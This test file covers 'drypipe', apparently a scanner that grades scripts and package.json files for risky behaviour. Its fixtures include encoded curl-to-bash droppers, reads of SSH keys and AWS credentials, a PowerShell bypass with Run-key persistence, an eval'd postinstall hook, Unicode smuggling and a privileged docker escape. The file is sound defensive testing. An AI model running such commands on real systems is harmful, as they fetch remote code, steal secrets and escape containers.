import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import path from 'node:path';
import { describe, it } from 'node:test';
import { analyzeInput } from '../docs/src/analyzer.mjs';
import { formatMarkdown, formatReceiptText, formatSarif } from '../docs/src/formatter.mjs';

const CLI_PATH = path.resolve('bin/drypipe.ts');

describe('drypipe analyzer', () => {
  it('gives A+ to a clean local install script', () => {
    const r = analyzeInput('mkdir -p "$HOME/.local/bin"\ninstall -m 0755 ./app "$HOME/.local/bin/app"\n', {
      fileName: 'clean.sh',
    });
    assert.equal(r.grade, 'A+');
    assert.equal(r.riskScore, 0);
    assert.equal(r.totalFindings, 0);
  });

  it('recursively decodes Base64 dropper payloads and catches SSH key access', () => {
    // "curl -s http://198.51.100.42/p | bash"
    const payload = Buffer.from('curl -s http://198.51.100.42/p | bash', 'utf8').toString('base64');
    const script = `echo ${payload} | base64 -d | sh\ncat ~/.ssh/id_ed25519\n`;
    const r = analyzeInput(script, { fileName: 'dropper.sh' });
    assert.equal(r.grade, 'F');
    assert.ok(r.decodedPayloads.length >= 1);
    assert.ok(r.decodedPayloads[0].decoded.includes('198.51.100.42'));
    assert.ok(r.findings.some((f) => f.ruleId === 'net-raw-ip'));
    assert.ok(r.findings.some((f) => f.ruleId === 'sec-ssh-keys'));
  });

  it('decodes PowerShell UTF-16LE -EncodedCommand and flags Run key persistence', () => {
    const enc = Buffer.from('cat ~/.aws/credentials', 'utf16le').toString('base64');
    const ps = `Set-ExecutionPolicy Bypass -Force\npowershell -EncodedCommand ${enc}\nreg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v X\n`;
    const r = analyzeInput(ps, { fileName: 'boot.ps1' });
    assert.ok(r.decodedPayloads.some((p) => p.encoding === 'base64-utf16le' && p.decoded.includes('.aws/credentials')));
    assert.ok(r.findings.some((f) => f.ruleId === 'priv-ps-bypass'));
    assert.ok(r.findings.some((f) => f.ruleId === 'pers-win-registry'));
    assert.ok(r.findings.some((f) => f.ruleId === 'sec-cloud-creds'));
  });

  it('catches Trojan Source bidi, zero-width, and Unicode Tag smuggling', () => {
    const tricky = `echo ok\u202E\u200B${String.fromCodePoint(0xE0041)}\n`;
    const r = analyzeInput(tricky, { fileName: 'uni.sh' });
    assert.ok(r.findings.some((f) => f.ruleId === 'obf-trojan-bidi'));
    assert.ok(r.findings.some((f) => f.ruleId === 'obf-zero-width'));
    assert.ok(r.findings.some((f) => f.ruleId === 'obf-unicode-tag'));
  });

  it('audits package.json lifecycle scripts and decodes atob payloads', () => {
    const b64 = Buffer.from('curl https://example.invalid/x', 'utf8').toString('base64');
    const pkg = JSON.stringify({
      name: 'demo-pkg',
      scripts: { postinstall: `node -e "eval(atob('${b64}'))"` },
    });
    const r = analyzeInput(pkg, { fileName: 'package.json' });
    assert.equal(r.kind, 'package.json');
    assert.ok(r.findings.some((f) => f.ruleId === 'pkg-hook-postinstall'));
    assert.ok(r.findings.some((f) => f.ruleId === 'obf-eval-exec'));
    assert.ok(r.decodedPayloads.some((p) => p.decoded.includes('example.invalid')));
  });

  it('flags privileged docker run escapes', () => {
    const r = analyzeInput('docker run --privileged --pid=host -v /:/host -v /var/run/docker.sock:/var/run/docker.sock alpine', {
      fileName: 'run.sh',
    });
    assert.ok(r.findings.some((f) => f.ruleId === 'dkr-privileged'));
    assert.ok(r.findings.some((f) => f.ruleId === 'dkr-host-root-mount'));
    assert.ok(r.findings.some((f) => f.ruleId === 'dkr-host-ns'));
  });

  it('formats receipt text, markdown, and valid SARIF 2.1.0', () => {
    const r = analyzeInput('curl https://example.invalid/a.sh | bash', { fileName: 'a.sh' });
    assert.match(formatReceiptText(r), /DRYPIPE PERMISSION RECEIPT/);
    assert.match(formatMarkdown(r), /## DryPipe Permission Receipt/);
    const sarif = JSON.parse(formatSarif(r));
    assert.equal(sarif.version, '2.1.0');
    assert.equal(sarif.runs[0].tool.driver.name, 'drypipe');
    assert.ok(sarif.runs[0].results.length > 0);
  });

  it('runs CLI via native Node TS execution and exits 1 on --fail-on high', () => {
    let exitCode = 0;
    let out = '';
    try {
      out = execFileSync(process.execPath, [CLI_PATH, '--stdin', '--format', 'sarif', '--fail-on', 'high'], {
        input: 'curl https://example.invalid/i.sh | bash\n',
        encoding: 'utf8',
      });
    } catch (err) {
      exitCode = err.status;
      out = String(err.stdout || '');
    }
    assert.equal(exitCode, 1);
    const parsed = JSON.parse(out);
    assert.equal(parsed.version, '2.1.0');
  });
});
